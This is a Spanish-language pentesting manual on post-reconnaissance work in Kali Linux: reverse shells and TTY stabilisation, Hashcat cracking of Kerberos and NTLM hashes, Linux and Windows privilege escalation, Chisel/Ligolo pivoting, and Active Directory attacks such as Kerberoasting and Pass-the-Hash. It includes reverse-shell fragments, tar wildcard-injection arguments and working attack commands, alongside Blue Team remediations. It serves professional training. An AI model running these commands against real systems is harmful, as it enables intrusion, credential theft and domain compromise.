---
title: "Kali Linux 02 · Explotación, Cracking Offline, Escalada de Privilegios y Active Directory"
order: 37
category: "Ciberseguridad"
description: "Manual avanzado de pentesting estilo OSCP en Kali Linux: explotación web y binaria controlada, cracking offline con Hashcat y John, escalada de privilegios Linux/Windows, pivoting SOCKS y ataque/defensa de Active Directory (Kerberoasting, BloodHound, Pass-the-Hash)."
readTimeMinutes: 50
---

# Kali Linux 02 · Explotación, Cracking Offline, Escalada de Privilegios y Active Directory

## 1. Introducción técnica y propósito operativo en entornos reales

En una auditoría de penetración profesional (*Penetration Testing* de caja gris o caja negra bajo metodología PTES / OSCP), la fase de reconocimiento apenas dibuja el mapa de la superficie de ataque. El verdadero valor operativo para la organización auditada emerge cuando el especialista logra demostrar de forma controlada, reproducible y con evidencia forense cómo una debilidad aislada —una vulnerabilidad de deserialización, una contraseña reutilizada, un permiso SUID mal configurado o una delegación Kerberos excesiva— se encadena hasta comprometer la identidad central del negocio: el controlador de dominio (**Domain Controller**) en Active Directory.

Trabajar exclusivamente con exploits automáticos tipo *point-and-click* sin comprender la mecánica interna de las cargas útiles (*payloads*), los formatos de hashes criptográficos, la semántica de los tokens de Windows o los grafos de confianza de LDAP suele provocar dos fallos graves en producción: primero, bloqueos involuntarios de cuentas o caídas de servicios críticos; segundo, incapacidad de adaptar un exploit cuando un EDR, una regla de firewall saliente o un segmento aislado bloquean la shell inversa convencional. Este manual profundiza en el ciclo post-reconocimiento desde Kali Linux: búsqueda y adaptación responsable de exploits, ruptura criptográfica offline con **Hashcat** y **John the Ripper**, escalada de privilegios sistemática en Linux y Windows, movimiento lateral mediante túneles **Chisel/Ligolo-ng** y técnicas modernas sobre **Active Directory** junto con su telemetría defensiva para el Blue Team.

---

## 2. Arquitectura del ciclo completo de post-reconocimiento y componentes clave

![Ciclo Completo OSCP / Pentesting en Kali: Explotación, PrivEsc, Cracking y AD](/illustrations/manuals/kali-linux-explotacion-privesc-ad.svg)

El diagrama arquitectónico resume las cinco etapas interdependientes que transforman un hallazgo inicial en un informe ejecutivo de riesgo real y remediación:

1. **Estación de ataque Kali Linux (C2 / Staging):** Concentra los listeners (`nc`, `rlwrap`, `msfconsole multi/handler`), servidores efímeros de entrega de artefactos (`python3 -m http.server`, `impacket-smbserver`), diccionarios curados (`/usr/share/wordlists/rockyou.txt`, SecLists) y herramientas de correlación gráfica (**BloodHound / Neo4j**).
2. **Vector de Acceso Inicial (Initial Access & Exploitation):** Valida vulnerabilidades confirmadas mediante `searchsploit`, PoCs en Python/C modificadas manualmente o inyecciones web (SQLi, SSTI, deserialización, LFI a RCE) diferenciando entre **Bind Shell**, **Reverse Shell** y **Web Shell** según la dirección permitida por las ACLs perimetrales.
3. **Cracking Offline y Análisis Criptográfico:** Evita ataques de fuerza bruta ruidosos contra el servicio de autenticación en red (que disparan *Account Lockout* o alertas SIEM). Extrae hashes locales (`/etc/shadow`, SAM, NTDS.dit) o material Kerberos (`TGS-REP`, `AS-REP`) para atacarlos localmente mediante GPU/CPU y reglas de mutación deterministas.
4. **Escalada de Privilegios Local (Local PrivEsc):** Convierte una sesión de usuario sin privilegios (`www-data`, `svc_web`, `NT AUTHORITY\NETWORK SERVICE`) en `root` o `NT AUTHORITY\SYSTEM` explotando fallos de configuración del sistema operativo, capacidades del kernel, servicios con rutas sin comillas o privilegios de impersonación de tokens.
5. **Pivoting y Dominación de Active Directory:** Convierte el host comprometido (*Dual-Homed*) en un punto de salto de red mediante proxies SOCKS4/5 o interfaces TUN en capa 3, permitiendo enumerar subredes internas, construir el grafo de rutas de ataque de Active Directory y ejecutar movimiento lateral autenticado sin necesidad de conocer la contraseña en texto claro.

---

## 3. Deep-dive técnico: mecánica de shells, hashes y protocolos de autenticación

### 3.1 Reverse Shell vs Bind Shell y estabilización de TTY

Cuando se consigue ejecución remota de código (RCE), el firewall perimetral suele bloquear conexiones entrantes hacia puertos altos del servidor víctima, pero permite conexiones salientes hacia puertos estándar como `443/tcp` o `53/tcp`. En una **Reverse Shell**, el objetivo inicia la conexión TCP saliente hacia el puerto donde Kali escucha (`nc -lvnp 443`). En una **Bind Shell**, el objetivo abre un socket en escucha y Kali se conecta hacia él, útil únicamente cuando no existe NAT ni filtrado de entrada pero las salidas están bloqueadas.

Las shells crudas generadas por `bash -i >& /dev/tcp/...` o Python carecen de un pseudoterminal (**PTY**) completo: no propagan señales `SIGINT` (`Ctrl+C` mata el listener en Kali en lugar del subproceso remoto), no soportan autocompletado ni editores como `vim` o `sudo` interactivo. La estabilización de TTY en Linux asigna una PTY mediante `python3 -c 'import pty; pty.spawn("/bin/bash")'`, suspende la sesión (`Ctrl+Z`), configura el terminal local en modo *raw* sin eco (`stty raw -echo; fg`) y exporta `TERM=xterm-256color` junto con las dimensiones `stty rows X cols Y`.

### 3.2 Anatomía de hashes Unix, Windows y Kerberos

Para elegir el modo exacto en **Hashcat** (`-m`) o **John**, el auditor debe reconocer la estructura interna de cada hash:

- **Linux `/etc/shadow`:** Utiliza el formato modular `$id$salt$digest`. El identificador `$1$` corresponde a MD5crypt, `$5$` a SHA-256crypt, `$6$` a SHA-512crypt (5,000 rondas por defecto) y `$y$` o `$2b$` a yescrypt/bcrypt en distribuciones modernas. La presencia de un *salt* único por usuario impide el uso de *Rainbow Tables* precalculadas.
- **Windows SAM / NTDS (NTLM):** Contrariamente a la creencia popular, Windows moderno ya no almacena LM (salvo configuraciones heredadas inseguras), sino **NT Hash** (comúnmente llamado NTLM): es simplemente el hash **MD4** sin *salt* de la contraseña codificada en **UTF-16LE** (`Hashcat -m 1000`). Al carecer de *salt*, dos usuarios con la misma clave tienen exactamente el mismo hash NT, y el propio hash sirve como credencial directa en **Pass-the-Hash (PtH)** porque los protocolos NTLMv1/v2 y SMB utilizan el hash NT como clave criptográfica derivada en el desafío/respuesta.
- **Net-NTLMv2 (Captura de red / Responder):** A diferencia del hash NT almacenable en SAM, Net-NTLMv2 es un protocolo desafío-respuesta (`Challenge` de 8 bytes enviado por el servidor + respuesta HMAC-MD5 del cliente). **No** se puede reutilizar directamente en Pass-the-Hash; debe someterse a cracking offline (`Hashcat -m 5600`) o retransmitirse en tiempo real (*NTLM Relay*) hacia un servicio objetivo que no exija firma SMB (*SMB Signing*).
- **Kerberoasting (TGS-REP `$krb5tgs$23$`):** Cualquier usuario autenticado del dominio puede solicitar un Ticket Granting Service (**TGS**) para cualquier cuenta que tenga un **Service Principal Name (SPN)** registrado. El KDC cifra la porción crítica del ticket con el hash NT de la cuenta de servicio (RC4-HMAC tipo `23`, `Hashcat -m 13100`, o AES-256 tipo `18`, `Hashcat -m 19700`). Dado que el ticket llega a la máquina del atacante, puede descifrarse completamente offline sin volver a contactar al controlador de dominio.

---

## 4. Tablas de referencia comparativa para operación en campo

### Tabla 1: Referencia rápida de formatos de hash, modos Hashcat y origen forense

| Tipo de Hash / Artefacto | Prefijo o Estructura Típica | Modo Hashcat (`-m`) | Origen de Extracción | Reutilizable sin Cracking |
| :--- | :--- | :--- | :--- | :--- |
| **NTLM (NT Hash)** | `aad3b435b51404eeaad3b435b51404ee:31d6cfe0d...` (32 hex) | `1000` | Volcado SAM, LSASS, `secretsdump.py` (NTDS.dit) | **Sí** (Pass-the-Hash / Overpass-the-Hash) |
| **Net-NTLMv2** | `usuario::DOMINIO:1122334455667788:HMAC:BLOB` | `5600` | Responder (LLMNR/NBT-NS), captura PCAP SMB/HTTP | **No** (solo cracking offline o NTLM Relay en tiempo real) |
| **Kerberos TGS (RC4)** | `$krb5tgs$23$*user$realm$spn*$...` | `13100` | `GetUserSPNs.py` o Rubeus (Kerberoasting) | **No** (requiere cracking offline del secreto de servicio) |
| **Kerberos AS-REP** | `$krb5asrep$23$user@DOMINIO:...` | `18200` | `GetNPUsers.py` (cuentas sin Pre-Auth Kerberos) | **No** (requiere cracking offline) |
| **Linux SHA-512crypt** | `$6$rounds=...$salt$86chars` | `1800` | `/etc/shadow` (requiere privilegio `root` o lectura shadow) | **No** (lento por diseño; sensible a reglas focalizadas) |
| **SSH Private Key (AES)** | `-----BEGIN OPENSSH PRIVATE KEY-----` | `22911`–`22951` (o `ssh2john`) | `~/.ssh/id_rsa` o `id_ed25519` cifrada con passphrase | **No** (requiere romper la passphrase) |

### Tabla 2: Vectores de Escalada de Privilegios (Linux vs Windows) y detección defensiva

| Plataforma | Vector de Escalada | Comando de Auditoría / Verificación | Mecanismo de Explotación | Remediación Blue Team |
| :--- | :--- | :--- | :--- | :--- |
| **Linux** | **Permisos `sudo` inseguros** | `sudo -l` | Binarios en GTFOBins (`vim`, `find`, `less`, `python3`) con `NOPASSWD` o `LD_PRELOAD` | Restringir comandos exactos con ruta absoluta y argumentos; eliminar `env_keep+=LD_PRELOAD` |
| **Linux** | **Binarios SUID / Capabilities** | `find / -perm -4000 2>/dev/null`; `getcap -r / 2>/dev/null` | Ejecución bajo UID efectivo `0` o `cap_setuid+ep` en intérpretes | Auditar inventario SUID/capabilities; aplicar principio de mínimo privilegio |
| **Linux** | **Cron Jobs / Writable PATH** | `cat /etc/crontab`; `pspy64` | Modificar script ejecutado por `root` o secuestrar comodines (`tar *`) | Permisos `0700` propiedad de `root`, rutas absolutas y sin `*` en scripts cron |
| **Windows** | **`SeImpersonatePrivilege`** | `whoami /priv` | Cuentas de servicio (IIS, SQL) abusan de named pipes (PrintSpoofer / GodPotato) | Aislar cuentas de servicio, revisar membresías y aplicar parches de RPC/DCOM |
| **Windows** | **Servicios / Unquoted Paths** | `wmic service get name,pathname,startmode`; `accesschk.exe` | Escribir binario malicioso en ruta intermedia con espacios sin comillas o ACL débil | Entrecomillar siempre `ImagePath` en registro y endurecer ACLs con `icacls` |
| **Windows** | **AlwaysInstallElevated / Creds** | `reg query HKCU\...\Installer`; `cmdkey /list` | Paquetes MSI ejecutados como `SYSTEM` o credenciales cacheadas en memoria/DPAPI | Deshabilitar GPO `AlwaysInstallElevated` y limpiar credenciales almacenadas |

---

## 5. Flujo operativo comentado: explotación, cracking, pivoting y Active Directory

### 5.1 Búsqueda y adaptación de exploits + Cracking offline con reglas

Nunca ejecutes un script descargado de internet sin auditar su código fuente línea por línea. En Kali Linux, `searchsploit` consulta la base local de Exploit-DB para inspeccionar y copiar el código al directorio de trabajo actual:

```bash
# 1. Buscar vulnerabilidades conocidas por producto y versión exacta
searchsploit "Apache 2.4.49"
searchsploit -m exploits/linux/webapps/50383.sh

# 2. Auditar el código antes de ejecutar y comprobar dependencias o IPs hardcodeadas
head -n 40 50383.sh

# 3. Cracking offline de un hash Kerberos TGS capturado usando diccionario + reglas de mutación
#    -O activa kernels optimizados (limita longitud de clave <= 27 en algunos algoritmos)
hashcat -m 13100 -a 0 tgs_hashes.txt /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule --force -O

# 4. Consultar contraseñas ya recuperadas en el potfile de Hashcat
hashcat -m 13100 tgs_hashes.txt --show
```

**Salida de verificación esperada en Hashcat:**
```text
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*svc_sql$CORP.LOCAL$MSSQLSvc/db01.corp.local...
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Mod........: Rules (/usr/share/hashcat/rules/best64.rule)
Speed.#1.........: 412.8 MH/s
Recovered........: 1/1 (100.00%) Digests
$krb5tgs$23$*svc_sql$CORP.LOCAL$MSSQLSvc/db01.corp.local...:Verano2025!
```

Observa cómo `best64.rule` transforma palabras base del diccionario añadiendo mayúsculas iniciales, años y símbolos (`verano` → `Verano2025!`), multiplicando la tasa de éxito sin recurrir a fuerza bruta pura.

### 5.2 Escalada de privilegios en Linux y Windows: verificación de vectores

Una vez obtenida la sesión inicial y estabilizada la TTY, se evita lanzar scripts automáticos a ciegas sin entender qué buscan; primero se ejecutan comprobaciones manuales quirúrgicas y luego herramientas de apoyo como `linpeas.sh` o `winPEASx64.exe` transferidas por HTTP efímero:

```bash
# === En Kali Linux: servidor efímero para transferir herramientas ===
python3 -m http.server 8080

# === En víctima Linux: comprobación manual quirúrgica de vectores críticos ===
id; sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.*
ss -tulnp  # Detectar servicios escuchando solo en 127.0.0.1 (ej. Redis, MySQL, Grafana)
```

```powershell
# === En víctima Windows (CMD / PowerShell): auditoría inicial de privilegios ===
whoami /all
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
netstat -ano | findstr LISTENING
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Si `whoami /priv` revela `SeImpersonatePrivilege` habilitado (`Enabled`) en una cuenta de servicio web o base de datos, el atacante puede forzar una autenticación local de `NT AUTHORITY\SYSTEM` hacia una tubería con nombre (*Named Pipe*) controlada y duplicar el token primario resultante.

### 5.3 Pivoting de red con Ligolo-ng / Chisel y ataque a Active Directory con Impacket

Cuando el servidor comprometido tiene dos interfaces (`10.10.14.x` hacia Kali/DMZ y `172.16.50.10/24` hacia la red interna de Active Directory), es imprescindible enrutar el tráfico de las herramientas de Kali hacia la subred oculta. **Chisel** crea un túnel SOCKS5 inverso sobre HTTP/WebSocket gestionado con `proxychains4`, mientras que **Ligolo-ng** crea una interfaz `tun` nativa que permite usar `nmap`, `impacket` y `evil-winrm` sin prefijos de proxy:

```bash
# === En Kali: iniciar servidor Chisel esperando conexión inversa en puerto 8000 ===
chisel server -p 8000 --reverse

# === En host pivote (Linux/Windows): conectar hacia Kali abriendo SOCKS5 remoto ===
./chisel client 10.10.14.5:8000 R:socks

# Verificar /etc/proxychains4.conf -> socks5 127.0.0.1 1080
# Ejecutar enumeración BloodHound y Kerberoasting a través del túnel SOCKS5
proxychains4 -q bloodhound-python -d corp.local -u 'j.perez' -p 'Clave123!' \
  -ns 172.16.50.10 -c All --zip

proxychains4 -q impacket-GetUserSPNs corp.local/j.perez:'Clave123!' \
  -dc-ip 172.16.50.10 -request -outputfile tgs_hashes.txt

# Movimiento lateral con Pass-the-Hash una vez obtenido el hash NT de un administrador local
proxychains4 -q netexec smb 172.16.50.11 -u Administrator \
  -H 31d6cfe0d16ae931b73c59d7e0c089c0 -x "whoami"
```

**Salida de verificación con NetExec (`nxc`) en Pass-the-Hash:**
```text
SMB         172.16.50.11    445    FILESRV01        [*] Windows Server 2022 Build 20348 x64 (name:FILESRV01) (domain:CORP.LOCAL) (signing:True) (SMBv1:False)
SMB         172.16.50.11    445    FILESRV01        [+] CORP.LOCAL\Administrator:31d6cfe0d16ae931b73c59d7e0c089c0 (Pwn3d!)
SMB         172.16.50.11    445    FILESRV01        nt authority\system
```

La etiqueta `(Pwn3d!)` confirma que la cuenta tiene permisos administrativos locales sobre `FILESRV01` (típicamente pertenencia al grupo local `Administrators` y acceso al recurso `ADMIN$`), permitiendo ejecución remota mediante `impacket-psexec`, `impacket-wmiexec` o `evil-winrm -H <hash>`.

---

## 6. Escenario práctico resuelto: compromiso en cadena de un dominio corporativo

**Contexto del laboratorio autorizado:** Una empresa financiera expone un portal interno en DMZ (`10.10.20.15`). El equipo Red Team dispone de alcance completo sobre la DMZ y la red corporativa trasera (`172.16.80.0/24`).

1. **Acceso Inicial (DMZ):** Durante la enumeración web se identifica un endpoint de plantilla vulnerable a *Server-Side Template Injection (SSTI)* en Python Jinja2. Se valida ejecución de comandos con `id` (`uid=1001(appuser)`) y se obtiene una Reverse Shell hacia el puerto `443/tcp` de Kali, estabilizando inmediatamente la PTY con `stty raw -echo`.
2. **Escalada Local en Linux:** Al ejecutar `sudo -l`, se descubre `(root) NOPASSWD: /usr/bin/tar -czf /backups/app.tar.gz *` dentro de un script cron o wrapper editable. Mediante *Wildcard Injection* (`--checkpoint=1 --checkpoint-action=exec=sh shell.sh`) o aprovechando un binario `python3` con capacidad `cap_setuid+ep` detectada vía `getcap`, se escala a `uid=0(root)`.
3. **Recolección en el host y Pivoting:** En `/opt/app/.env` aparecen credenciales de servicio de dominio (`CORP\svc_portal:Portal2024$`), y `ip a` muestra una segunda tarjeta `ens192` en `172.16.80.25/24`. Se despliega el agente `ligolo-ng` en el servidor DMZ conectando hacia el proxy en Kali (`11601/tcp`), levantando la interfaz `ligolo` y añadiendo `ip route add 172.16.80.0/24 dev ligolo`.
4. **Enumeración de Active Directory y Kerberoasting:** Con acceso directo L3, se lanza `bloodhound-python` usando `svc_portal`. Al importar el ZIP en BloodHound, la consulta *"Shortest Paths to Domain Admins"* revela que `svc_portal` puede solicitar TGS, y una cuenta `svc_backup` tiene un SPN registrado y además es miembro del grupo `Account Operators`. Se ejecuta `impacket-GetUserSPNs -request`, se rompe el hash TGS de `svc_backup` en 14 segundos con Hashcat (`-m 13100`) gracias a una política débil (`Backup2023!`), y como `Account Operators` permite modificar grupos no protegidos o restablecer cuentas elegibles, se escala sobre un servidor de aplicaciones que contiene en memoria LSASS (o archivo de respaldo) el hash NT de un administrador de dominio (`da_admin`) que había dejado una sesión RDP desconectada.
5. **Impacto y Remediación Demostrada:** Se extrae `NTDS.dit` de forma controlada mediante `impacket-secretsdump` sobre `DC01` (`172.16.80.10`) únicamente para demostrar el impacto y generar evidencia hash parcial censurada en el informe. Se recomienda: corregir SSTI con sandboxing/escapado estricto, eliminar `cap_setuid` innecesarias, migrar cuentas con SPN a **gMSA** (*Group Managed Service Accounts* con claves aleatorias de 120 caracteres rotadas automáticamente), habilitar **Protected Users** para cuentas privilegiadas (bloqueando delegación, RC4 y NTLM) y segmentar la DMZ impidiendo conexiones SMB/Kerberos desde el servidor web hacia la red interna.

---

## 7. Errores comunes y troubleshooting en producción

- **Corrupción de shell o pérdida del listener por `Ctrl+C`:** Ocurre al olvidar estabilizar la TTY. Solución preventiva: lanzar siempre `rlwrap nc -lvnp 443` en Kali para tener historial de flechas desde el segundo cero, y estabilizar con `python3 -c 'import pty; pty.spawn("/bin/bash")'` antes de lanzar herramientas interactivas.
- **Bloqueo masivo de cuentas en Active Directory (*Account Lockout*):** Lanzar diccionarios con `netexec` o `hydra` contra SMB/WinRM/LDAP sin verificar la política de bloqueo del dominio (`netexec smb DC01 -u user -p pass --pass-pol`) bloquea usuarios reales de producción en minutos. Regla de oro: realizar **Password Spraying** con máximo 1 o 2 intentos por ventana de observación (`Lockout Observation Window`), o priorizar ataques offline como Kerberoasting y AS-REP Roasting que no incrementan `badPwdCount`.
- **Fallo de Kerberos por desincronización horaria (`KRB_AP_ERR_SKEW`):** Kerberos rechaza tickets si el reloj de Kali difiere más de **5 minutos** del Controlador de Dominio. Solución: sincronizar con `sudo ntpdate <IP_DC>` o usar `faketime "$(ntpdate -q <IP_DC> | ...)" impacket-...` sin alterar el reloj del sistema anfitrión.
- **Fallo de `impacket-secretsdump` o Pass-the-Hash por `SMB Signing` / `UAC Remote Restrictions`:** En Windows modernos, las cuentas locales no `RID 500` sufren filtrado de token remoto (`LocalAccountTokenFilterPolicy = 0`). Asegúrate de probar con la cuenta `Administrator` nativa (`RID 500`) o con una cuenta de dominio privilegiada cuando valides movimiento lateral.
- **Proxychains lento o roto con UDP/ICMP:** SOCKS5 sobre `proxychains4` solo transporta tráfico **TCP** (y DNS encapsulado vía `proxy_dns`). No intentes usar `ping` ni escaneos UDP (`nmap -sU`) a través de `proxychains`; usa `nmap -sT -Pn` para TCP connect o cambia a **Ligolo-ng** cuando necesites enrutamiento transparente.

---

## 8. Checklist de dominio y verificación rápida

- [ ] Confirmas el alcance autorizado y validas estabilidad de la shell inversa (TTY completa con `stty raw -echo`) antes de enumerar el sistema.
- [ ] Sabes identificar visualmente hashes NTLM (`-m 1000`), Net-NTLMv2 (`-m 5600`), Kerberos TGS (`-m 13100`), AS-REP (`-m 18200`) y Linux SHA-512 (`-m 1800`).
- [ ] Ejecutas cracking offline con diccionarios y reglas (`best64.rule` / `OneRuleToRuleThemAll`) antes de intentar ataques en línea que arriesguen bloqueo de cuentas.
- [ ] Verificas sistemáticamente vectores manuales de PrivEsc (`sudo -l`, SUID, `getcap`, `cron`, `whoami /priv`, servicios sin comillas, credenciales en disco) en lugar de depender ciegamente de exploits de kernel inestables.
- [ ] Sabes establecer túneles de pivoting (`Chisel` SOCKS5 o `Ligolo-ng` TUN) y resolver rutas de ataque en Active Directory mediante `BloodHound` e `Impacket`.
- [ ] Documentas cada hallazgo con su contramedida exacta para Blue Team (gMSA, SMB Signing, Protected Users, Tiering de AD y mínimo privilegio).
